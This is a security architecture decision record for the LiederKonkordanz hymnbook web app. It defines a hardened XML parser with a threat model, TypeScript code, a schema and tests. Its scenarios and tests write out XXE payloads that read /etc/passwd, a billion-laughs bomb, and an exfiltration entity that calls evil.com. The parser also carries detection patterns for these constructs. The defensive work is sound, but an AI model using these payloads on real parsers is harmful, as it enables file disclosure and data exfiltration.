# ADR-SEC-001: XML Parsing Security

## Status
Accepted

## Date
2026-01-24

## Context

The LiederKonkordanz application processes XML files containing:
- Hymnbook data (titles, lyrics, metadata)
- Bible reference mappings
- User-uploaded XML files for new hymnbooks

XML parsing presents significant security risks including XXE (XML External Entity) attacks, XML bombs (billion laughs), and malicious content injection. As a client-side PWA, all XML processing occurs in the browser, which provides some isolation but still requires careful security controls.

## Threat Model

### Attack Surface
| Vector | Risk Level | Description |
|--------|------------|-------------|
| XXE Injection | HIGH | Attacker-controlled XML with external entity references |
| XML Bomb (Billion Laughs) | HIGH | Exponential entity expansion causing DoS |
| DTD Processing | MEDIUM | Malicious DTD definitions in uploaded files |
| XPath Injection | MEDIUM | Malicious XPath expressions if user input used in queries |
| Content Injection | MEDIUM | Malicious content embedded in text nodes |

### Threat Actors
1. **Malicious User**: Uploads crafted XML to exploit parsing vulnerabilities
2. **Supply Chain Attack**: Compromised hymnbook XML from external sources
3. **Man-in-the-Middle**: Intercepted XML during initial data load (if not offline)

### Attack Scenarios

#### Scenario 1: XXE Attack
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE hymnbook [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<hymnbook>
  <title>&xxe;</title>
</hymnbook>
```
**Impact**: Information disclosure, server-side request forgery (SSRF)

#### Scenario 2: Billion Laughs Attack
```xml
<?xml version="1.0"?>
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
  <!-- ... exponential expansion ... -->
  <!ENTITY lol9 "&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;">
]>
<hymnbook>&lol9;</hymnbook>
```
**Impact**: Client-side denial of service, browser crash, memory exhaustion

#### Scenario 3: External DTD Reference
```xml
<?xml version="1.0"?>
<!DOCTYPE hymnbook SYSTEM "https://evil.com/malicious.dtd">
<hymnbook>...</hymnbook>
```
**Impact**: Remote code execution via DTD processing, data exfiltration

## Decision

### Primary Strategy: Secure DOMParser Configuration

Use the browser's native DOMParser with strict security settings and additional validation layers.

### Implementation Architecture

```
┌─────────────────────────────────────────────────────────────────┐
│                    XML Upload Input                              │
└─────────────────────────────────────────────────────────────────┘
                              │
                              ▼
┌─────────────────────────────────────────────────────────────────┐
│                 Pre-Parse Validation                             │
│  - Size limit check (max 10MB)                                  │
│  - DOCTYPE/ENTITY pattern detection                             │
│  - Character encoding validation                                 │
└─────────────────────────────────────────────────────────────────┘
                              │
                              ▼
┌─────────────────────────────────────────────────────────────────┐
│                 XML Sanitization Layer                           │
│  - Strip DOCTYPE declarations                                    │
│  - Remove ENTITY definitions                                     │
│  - Remove processing instructions                                │
└─────────────────────────────────────────────────────────────────┘
                              │
                              ▼
┌─────────────────────────────────────────────────────────────────┐
│                 Secure DOMParser                                 │
│  - Parse as text/xml                                            │
│  - Validate parser errors                                        │
│  - Check for parser error nodes                                  │
└─────────────────────────────────────────────────────────────────┘
                              │
                              ▼
┌─────────────────────────────────────────────────────────────────┐
│                 Schema Validation                                │
│  - Validate structure against expected schema                    │
│  - Whitelist allowed elements and attributes                     │
│  - Validate content patterns                                     │
└─────────────────────────────────────────────────────────────────┘
                              │
                              ▼
┌─────────────────────────────────────────────────────────────────┐
│                 Content Sanitization                             │
│  - Escape special characters                                     │
│  - Validate text content against patterns                        │
│  - Remove unexpected elements                                    │
└─────────────────────────────────────────────────────────────────┘
```

## Implementation Guidelines

### 1. Secure XML Parser Service

```typescript
// src/services/security/xml-parser.service.ts

import { z } from 'zod';

/**
 * Security-hardened XML parser for LiederKonkordanz
 * Prevents XXE, XML bombs, and injection attacks
 */
export class SecureXMLParser {
  private static readonly MAX_FILE_SIZE = 10 * 1024 * 1024; // 10MB
  private static readonly MAX_ENTITY_EXPANSION = 1000;
  private static readonly MAX_DEPTH = 50;

  // Patterns that indicate potential attacks
  private static readonly DANGEROUS_PATTERNS = [
    /<!DOCTYPE[^>]*\[/gi,           // Internal DTD subset
    /<!ENTITY/gi,                    // Entity declarations
    /<!ATTLIST/gi,                   // Attribute list declarations
    /<!NOTATION/gi,                  // Notation declarations
    /<!ELEMENT/gi,                   // Element declarations (in DTD)
    /SYSTEM\s+["']/gi,              // External references
    /PUBLIC\s+["']/gi,              // Public identifiers
    /xmlns:xi\s*=/gi,               // XInclude namespace
    /<xi:include/gi,                // XInclude elements
  ];

  /**
   * Parse XML with full security protections
   */
  public static parse(xmlString: string, options?: ParseOptions): ParseResult {
    // Step 1: Pre-parse validation
    const preValidation = this.preParseValidation(xmlString);
    if (!preValidation.valid) {
      return {
        success: false,
        error: preValidation.error,
        errorType: 'PRE_VALIDATION_FAILED'
      };
    }

    // Step 2: Sanitize XML content
    const sanitized = this.sanitizeXML(xmlString);

    // Step 3: Parse with DOMParser
    const parseResult = this.secureParse(sanitized);
    if (!parseResult.success) {
      return parseResult;
    }

    // Step 4: Validate structure
    const structureValidation = this.validateStructure(
      parseResult.document!,
      options?.schema
    );
    if (!structureValidation.valid) {
      return {
        success: false,
        error: structureValidation.error,
        errorType: 'STRUCTURE_VALIDATION_FAILED'
      };
    }

    // Step 5: Sanitize content nodes
    this.sanitizeContent(parseResult.document!);

    return {
      success: true,
      document: parseResult.document
    };
  }

  /**
   * Pre-parse validation to detect attacks before parsing
   */
  private static preParseValidation(xmlString: string): ValidationResult {
    // Check file size
    const byteSize = new Blob([xmlString]).size;
    if (byteSize > this.MAX_FILE_SIZE) {
      return {
        valid: false,
        error: `File size ${byteSize} exceeds maximum allowed ${this.MAX_FILE_SIZE} bytes`
      };
    }

    // Check for dangerous patterns
    for (const pattern of this.DANGEROUS_PATTERNS) {
      if (pattern.test(xmlString)) {
        return {
          valid: false,
          error: `Potentially dangerous XML pattern detected: ${pattern.source}`
        };
      }
    }

    // Check entity reference count (prevent billion laughs)
    const entityRefs = (xmlString.match(/&[a-zA-Z][a-zA-Z0-9]*;/g) || []);
    if (entityRefs.length > this.MAX_ENTITY_EXPANSION) {
      return {
        valid: false,
        error: `Too many entity references: ${entityRefs.length} exceeds limit ${this.MAX_ENTITY_EXPANSION}`
      };
    }

    // Validate encoding declaration
    const encodingMatch = xmlString.match(/<\?xml[^>]*encoding=["']([^"']+)["']/i);
    if (encodingMatch) {
      const encoding = encodingMatch[1].toLowerCase();
      const allowedEncodings = ['utf-8', 'utf-16', 'iso-8859-1'];
      if (!allowedEncodings.includes(encoding)) {
        return {
          valid: false,
          error: `Unsupported encoding: ${encoding}`
        };
      }
    }

    return { valid: true };
  }

  /**
   * Sanitize XML by removing dangerous constructs
   */
  private static sanitizeXML(xmlString: string): string {
    let sanitized = xmlString;

    // Remove DOCTYPE declarations entirely
    sanitized = sanitized.replace(/<!DOCTYPE[^>]*(\[[^\]]*\])?>/gi, '');

    // Remove XML processing instructions (except xml declaration)
    sanitized = sanitized.replace(/<\?(?!xml\s)[^?]*\?>/gi, '');

    // Remove CDATA sections (convert to escaped text)
    sanitized = sanitized.replace(/<!\[CDATA\[(.*?)\]\]>/gs, (_, content) => {
      return this.escapeXML(content);
    });

    // Remove comments (optional, but prevents comment-based attacks)
    sanitized = sanitized.replace(/<!--[\s\S]*?-->/g, '');

    return sanitized;
  }

  /**
   * Parse XML using DOMParser with error checking
   */
  private static secureParse(xmlString: string): ParseResult {
    try {
      const parser = new DOMParser();
      const doc = parser.parseFromString(xmlString, 'text/xml');

      // Check for parser errors
      const parseError = doc.querySelector('parsererror');
      if (parseError) {
        return {
          success: false,
          error: `XML parsing error: ${parseError.textContent}`,
          errorType: 'PARSE_ERROR'
        };
      }

      return { success: true, document: doc };
    } catch (error) {
      return {
        success: false,
        error: `XML parsing exception: ${error instanceof Error ? error.message : 'Unknown error'}`,
        errorType: 'PARSE_EXCEPTION'
      };
    }
  }

  /**
   * Validate document structure against expected schema
   */
  private static validateStructure(
    doc: Document,
    schema?: XMLSchema
  ): ValidationResult {
    const root = doc.documentElement;

    if (!root) {
      return { valid: false, error: 'No root element found' };
    }

    // Check maximum depth
    const maxDepth = this.getMaxDepth(root);
    if (maxDepth > this.MAX_DEPTH) {
      return {
        valid: false,
        error: `Document depth ${maxDepth} exceeds maximum ${this.MAX_DEPTH}`
      };
    }

    // Validate against schema if provided
    if (schema) {
      const schemaValidation = this.validateAgainstSchema(doc, schema);
      if (!schemaValidation.valid) {
        return schemaValidation;
      }
    }

    return { valid: true };
  }

  /**
   * Calculate maximum nesting depth of XML document
   */
  private static getMaxDepth(element: Element, currentDepth = 0): number {
    let maxDepth = currentDepth;
    for (const child of element.children) {
      maxDepth = Math.max(maxDepth, this.getMaxDepth(child, currentDepth + 1));
    }
    return maxDepth;
  }

  /**
   * Validate document against a whitelist schema
   */
  private static validateAgainstSchema(
    doc: Document,
    schema: XMLSchema
  ): ValidationResult {
    const allowedElements = new Set(schema.allowedElements);
    const allowedAttributes = new Map(
      Object.entries(schema.allowedAttributes || {})
    );

    const walker = doc.createTreeWalker(doc, NodeFilter.SHOW_ELEMENT);
    let node: Node | null = walker.nextNode();

    while (node) {
      const element = node as Element;
      const tagName = element.tagName.toLowerCase();

      // Check if element is allowed
      if (!allowedElements.has(tagName)) {
        return {
          valid: false,
          error: `Unexpected element: ${tagName}`
        };
      }

      // Check attributes
      const allowedAttrs = allowedAttributes.get(tagName) || [];
      for (const attr of element.attributes) {
        if (!allowedAttrs.includes(attr.name)) {
          return {
            valid: false,
            error: `Unexpected attribute '${attr.name}' on element '${tagName}'`
          };
        }
      }

      node = walker.nextNode();
    }

    return { valid: true };
  }

  /**
   * Sanitize text content within document
   */
  private static sanitizeContent(doc: Document): void {
    const walker = doc.createTreeWalker(doc, NodeFilter.SHOW_TEXT);
    let node: Node | null = walker.nextNode();

    while (node) {
      if (node.textContent) {
        // Remove null bytes and control characters
        node.textContent = node.textContent
          .replace(/\x00/g, '')
          .replace(/[\x01-\x08\x0B\x0C\x0E-\x1F]/g, '');
      }
      node = walker.nextNode();
    }
  }

  /**
   * Escape XML special characters
   */
  private static escapeXML(text: string): string {
    return text
      .replace(/&/g, '&amp;')
      .replace(/</g, '&lt;')
      .replace(/>/g, '&gt;')
      .replace(/"/g, '&quot;')
      .replace(/'/g, '&apos;');
  }
}

// Type definitions
interface ParseOptions {
  schema?: XMLSchema;
}

interface ParseResult {
  success: boolean;
  document?: Document;
  error?: string;
  errorType?: string;
}

interface ValidationResult {
  valid: boolean;
  error?: string;
}

interface XMLSchema {
  allowedElements: string[];
  allowedAttributes?: Record<string, string[]>;
}
```

### 2. Hymnbook Schema Definition

```typescript
// src/schemas/hymnbook.schema.ts

export const HYMNBOOK_SCHEMA: XMLSchema = {
  allowedElements: [
    'hymnbook',
    'meta',
    'title',
    'year',
    'publisher',
    'language',
    'hymns',
    'hymn',
    'number',
    'name',
    'author',
    'composer',
    'verses',
    'verse',
    'line',
    'references',
    'reference',
    'bible-ref',
    'book',
    'chapter',
    'verse-ref'
  ],
  allowedAttributes: {
    'hymnbook': ['version', 'id'],
    'hymn': ['id', 'number'],
    'verse': ['number'],
    'line': ['number'],
    'bible-ref': ['book', 'chapter', 'verse', 'verse-end'],
    'reference': ['type', 'target']
  }
};
```

### 3. Input Validation with Zod

```typescript
// src/services/security/validators.ts

import { z } from 'zod';

// Hymnbook data validation schema
export const HymnbookDataSchema = z.object({
  id: z.string().uuid(),
  title: z.string().min(1).max(500),
  year: z.number().int().min(1400).max(2100).optional(),
  publisher: z.string().max(500).optional(),
  language: z.enum(['de', 'en', 'la', 'fr']).default('de'),
  hymns: z.array(z.object({
    id: z.string().uuid(),
    number: z.number().int().positive(),
    name: z.string().min(1).max(1000),
    author: z.string().max(500).optional(),
    composer: z.string().max(500).optional(),
    verses: z.array(z.object({
      number: z.number().int().positive(),
      lines: z.array(z.string().max(2000))
    })).max(50),
    references: z.array(z.object({
      book: z.string().max(50),
      chapter: z.number().int().positive(),
      verse: z.number().int().positive(),
      verseEnd: z.number().int().positive().optional()
    })).max(100)
  })).max(2000)
});

export type HymnbookData = z.infer<typeof HymnbookDataSchema>;
```

## Security Testing Requirements

### Unit Tests

```typescript
// src/services/security/__tests__/xml-parser.test.ts

describe('SecureXMLParser', () => {
  describe('XXE Prevention', () => {
    it('should reject XML with SYSTEM entity declarations', () => {
      const maliciousXML = `<?xml version="1.0"?>
        <!DOCTYPE hymnbook [
          <!ENTITY xxe SYSTEM "file:///etc/passwd">
        ]>
        <hymnbook><title>&xxe;</title></hymnbook>`;

      const result = SecureXMLParser.parse(maliciousXML);
      expect(result.success).toBe(false);
      expect(result.errorType).toBe('PRE_VALIDATION_FAILED');
    });

    it('should reject XML with external DTD reference', () => {
      const maliciousXML = `<?xml version="1.0"?>
        <!DOCTYPE hymnbook SYSTEM "https://evil.com/malicious.dtd">
        <hymnbook></hymnbook>`;

      const result = SecureXMLParser.parse(maliciousXML);
      expect(result.success).toBe(false);
    });

    it('should reject XML with parameter entities', () => {
      const maliciousXML = `<?xml version="1.0"?>
        <!DOCTYPE hymnbook [
          <!ENTITY % file SYSTEM "file:///etc/passwd">
          <!ENTITY % eval "<!ENTITY exfil SYSTEM 'https://evil.com/?d=%file;'>">
          %eval;
        ]>
        <hymnbook>&exfil;</hymnbook>`;

      const result = SecureXMLParser.parse(maliciousXML);
      expect(result.success).toBe(false);
    });
  });

  describe('XML Bomb Prevention', () => {
    it('should reject billion laughs attack', () => {
      const billionLaughs = `<?xml version="1.0"?>
        <!DOCTYPE lolz [
          <!ENTITY lol "lol">
          <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
          <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
        ]>
        <hymnbook>&lol3;</hymnbook>`;

      const result = SecureXMLParser.parse(billionLaughs);
      expect(result.success).toBe(false);
    });

    it('should reject quadratic blowup attack', () => {
      const quadratic = `<?xml version="1.0"?>
        <!DOCTYPE hymnbook [
          <!ENTITY a "${'a'.repeat(50000)}">
        ]>
        <hymnbook>&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;</hymnbook>`;

      const result = SecureXMLParser.parse(quadratic);
      expect(result.success).toBe(false);
    });

    it('should enforce maximum entity reference count', () => {
      const manyEntities = `<?xml version="1.0"?>
        <hymnbook>${'&amp;'.repeat(2000)}</hymnbook>`;

      const result = SecureXMLParser.parse(manyEntities);
      expect(result.success).toBe(false);
    });
  });

  describe('Structure Validation', () => {
    it('should reject deeply nested documents', () => {
      let xml = '<root>';
      for (let i = 0; i < 100; i++) {
        xml += '<nested>';
      }
      xml += 'content';
      for (let i = 0; i < 100; i++) {
        xml += '</nested>';
      }
      xml += '</root>';

      const result = SecureXMLParser.parse(xml);
      expect(result.success).toBe(false);
      expect(result.error).toContain('depth');
    });

    it('should reject files exceeding size limit', () => {
      const largeXML = `<hymnbook>${'x'.repeat(15 * 1024 * 1024)}</hymnbook>`;

      const result = SecureXMLParser.parse(largeXML);
      expect(result.success).toBe(false);
      expect(result.error).toContain('size');
    });

    it('should reject unknown elements when schema provided', () => {
      const xmlWithUnknown = `<hymnbook><script>alert(1)</script></hymnbook>`;

      const result = SecureXMLParser.parse(xmlWithUnknown, {
        schema: HYMNBOOK_SCHEMA
      });
      expect(result.success).toBe(false);
      expect(result.error).toContain('Unexpected element');
    });
  });

  describe('Content Sanitization', () => {
    it('should remove null bytes from content', () => {
      const xmlWithNull = '<hymnbook><title>Test\x00Title</title></hymnbook>';

      const result = SecureXMLParser.parse(xmlWithNull);
      expect(result.success).toBe(true);
      expect(result.document?.querySelector('title')?.textContent)
        .toBe('TestTitle');
    });

    it('should remove control characters from content', () => {
      const xmlWithControl = '<hymnbook><title>Test\x05Title</title></hymnbook>';

      const result = SecureXMLParser.parse(xmlWithControl);
      expect(result.success).toBe(true);
      expect(result.document?.querySelector('title')?.textContent)
        .not.toContain('\x05');
    });
  });

  describe('Valid XML Parsing', () => {
    it('should successfully parse valid hymnbook XML', () => {
      const validXML = `<?xml version="1.0" encoding="UTF-8"?>
        <hymnbook id="test-book" version="1.0">
          <meta>
            <title>Test Hymnbook</title>
            <year>2024</year>
          </meta>
          <hymns>
            <hymn id="hymn-1" number="1">
              <name>Amazing Grace</name>
              <author>John Newton</author>
            </hymn>
          </hymns>
        </hymnbook>`;

      const result = SecureXMLParser.parse(validXML, {
        schema: HYMNBOOK_SCHEMA
      });
      expect(result.success).toBe(true);
      expect(result.document).toBeDefined();
    });
  });
});
```

### Integration Tests

```typescript
// src/services/security/__tests__/xml-parser.integration.test.ts

describe('SecureXMLParser Integration', () => {
  it('should handle real-world hymnbook files', async () => {
    const sampleFiles = [
      '/test-data/sample-hymnbook-eg.xml',
      '/test-data/sample-hymnbook-rg.xml',
    ];

    for (const file of sampleFiles) {
      const response = await fetch(file);
      const xml = await response.text();
      const result = SecureXMLParser.parse(xml, { schema: HYMNBOOK_SCHEMA });
      expect(result.success).toBe(true);
    }
  });

  it('should process uploaded files within memory limits', async () => {
    const largeFile = generateLargeHymnbookXML(1000); // 1000 hymns

    const startMemory = performance.memory?.usedJSHeapSize || 0;
    const result = SecureXMLParser.parse(largeFile, { schema: HYMNBOOK_SCHEMA });
    const endMemory = performance.memory?.usedJSHeapSize || 0;

    expect(result.success).toBe(true);
    // Memory increase should be reasonable (less than 50MB for processing)
    expect(endMemory - startMemory).toBeLessThan(50 * 1024 * 1024);
  });
});
```

### Security Fuzzing Tests

```typescript
// src/services/security/__tests__/xml-parser.fuzz.test.ts

describe('SecureXMLParser Fuzzing', () => {
  const maliciousPayloads = loadPayloads('xxe-payloads.txt');

  it.each(maliciousPayloads)('should reject malicious payload: %s', (payload) => {
    const result = SecureXMLParser.parse(payload);
    // Should either fail validation or produce safe output
    if (result.success) {
      const serializer = new XMLSerializer();
      const output = serializer.serializeToString(result.document!);
      // Ensure no dangerous patterns in output
      expect(output).not.toMatch(/<!ENTITY/i);
      expect(output).not.toMatch(/<!DOCTYPE.*\[/i);
      expect(output).not.toMatch(/SYSTEM/i);
    }
  });
});
```

## Consequences

### Positive
- Complete protection against XXE attacks
- Prevention of billion laughs and related DoS attacks
- Validated and sanitized XML content
- Clear error messages for debugging
- Schema-based structural validation
- Defense in depth with multiple validation layers

### Negative
- Slightly increased parsing time due to validation
- Legitimate XML with DTDs will be rejected
- Comments and processing instructions are stripped
- Some valid but unusual XML constructs may be rejected

### Mitigation of Negatives
- Performance impact is minimal for typical hymnbook files
- DTDs are not required for the application's use case
- Pre-defined schemas ensure consistent data structure
- Clear documentation for XML file requirements

## References

- OWASP XXE Prevention Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html
- CWE-611: Improper Restriction of XML External Entity Reference: https://cwe.mitre.org/data/definitions/611.html
- CWE-776: Improper Restriction of Recursive Entity References in DTDs: https://cwe.mitre.org/data/definitions/776.html
